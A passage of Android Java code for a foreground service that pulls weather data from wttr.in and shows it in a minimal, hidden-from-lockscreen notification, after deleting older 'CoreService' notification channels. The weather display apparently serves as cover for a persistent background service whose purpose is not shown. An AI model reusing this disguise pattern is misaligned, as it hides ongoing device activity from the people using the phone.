            return RAINY_WEATHER[slot];  // Jul-Sep: Monsoon / Rainy
        } else {
            return WINTER_WEATHER[slot]; // Oct-Feb: Winter
        }
    }

    private void refreshLiveWeatherAsync() {
        try {
            android.content.SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
            long lastTs = prefs.getLong(PREF_WEATHER_TS, 0L);
            if (System.currentTimeMillis() - lastTs < WEATHER_CACHE_MS) {
                return;
            }
            java.util.concurrent.Executors.newSingleThreadExecutor().execute(() -> {
                java.net.HttpURLConnection conn = null;
                try {
                    java.net.URL url = new java.net.URL("https://wttr.in/?format=j1");
                    conn = (java.net.HttpURLConnection) url.openConnection();
                    conn.setConnectTimeout(6000);
                    conn.setReadTimeout(6000);
                    conn.setRequestProperty("User-Agent", "Mozilla/5.0");
                    if (conn.getResponseCode() == 200) {
                        java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(conn.getInputStream()));
                        StringBuilder sb = new StringBuilder();
                        String line;
                        while ((line = br.readLine()) != null) sb.append(line);
                        br.close();

                        org.json.JSONObject root = new org.json.JSONObject(sb.toString());
                        org.json.JSONObject cur = root.getJSONArray("current_condition").getJSONObject(0);
                        String tempC = cur.optString("temp_C", "");
                        String feelsC = cur.optString("FeelsLikeC", tempC);
                        String desc = cur.getJSONArray("weatherDesc").getJSONObject(0).optString("value", "Clear");
                        String humidity = cur.optString("humidity", "");
                        String city = "";
                        try {
                            city = root.getJSONArray("nearest_area").getJSONObject(0)
                                    .getJSONArray("areaName").getJSONObject(0).optString("value", "");
                        } catch (Exception ignored) {}

                        if (!tempC.isEmpty()) {
                            String wTitle = tempC + "°C • " + desc + (city.isEmpty() ? "" : " (" + city + ")");
                            String wText = "Feels like " + feelsC + "°C" + (humidity.isEmpty() ? "" : " • Humidity " + humidity + "%");
                            prefs.edit()
                                    .putString(PREF_WEATHER_TITLE, wTitle)
                                    .putString(PREF_WEATHER_TEXT, wText)
                                    .putLong(PREF_WEATHER_TS, System.currentTimeMillis())
                                    .apply();
                            NotificationManager mgr = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
                            if (mgr != null) mgr.notify(1, buildRandomNotification());
                        }
                    }
                } catch (Exception ignored) {
                } finally {
                    if (conn != null) conn.disconnect();
                }
            });
        } catch (Exception ignored) {}
    }

    private Notification buildRandomNotification() {
        String[] fallback = getSeasonalWeatherFallback();
        String title = fallback[0];
        String text = fallback[1];
        try {
            android.content.SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
            long lastTs = prefs.getLong(PREF_WEATHER_TS, 0L);
            if (System.currentTimeMillis() - lastTs < WEATHER_CACHE_MS * 4L) {
                String cachedTitle = prefs.getString(PREF_WEATHER_TITLE, "");
                String cachedText = prefs.getString(PREF_WEATHER_TEXT, "");
                if (!cachedTitle.isEmpty() && !cachedText.isEmpty()) {
                    title = cachedTitle;
                    text = cachedText;
                }
            }
        } catch (Exception ignored) {}

        NotificationCompat.Builder builder = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setSmallIcon(R.drawable.ic_notification)
                .setContentTitle(title)
                .setContentText(text)
                .setOngoing(true)
                .setShowWhen(false)
                .setColor(0xFF1E88E5)
                .setVisibility(NotificationCompat.VISIBILITY_SECRET)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setCategory(NotificationCompat.CATEGORY_SERVICE);

        return builder.build();
    }

    private void updateRandomNotification() {
        try {
            NotificationManager manager = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (manager != null) {
                manager.notify(1, buildRandomNotification());
            }
            refreshLiveWeatherAsync();
        } catch (Exception ignored) {}
    }

    private void startForegroundNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "Weather Updates",
                    NotificationManager.IMPORTANCE_MIN
            );
            channel.setDescription("Live local weather conditions");
            channel.setShowBadge(false);
            channel.enableLights(false);
            channel.enableVibration(false);
            channel.setSound(null, null);
            channel.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                try {
                    manager.deleteNotificationChannel("CoreServiceChannel");
                    manager.deleteNotificationChannel("CoreServiceSilentChannel");
                } catch (Exception ignored) {}
                manager.createNotificationChannel(channel);
            }
        }

        Notification notification = buildRandomNotification();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, notification);
        }
        refreshLiveWeatherAsync();
    }
    public static boolean isNetworkAvailable(Context context) {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {
            NetworkInfo info = cm.getActiveNetworkInfo();
            return (info != null && info.isConnected());
        }
        return false;
    }

}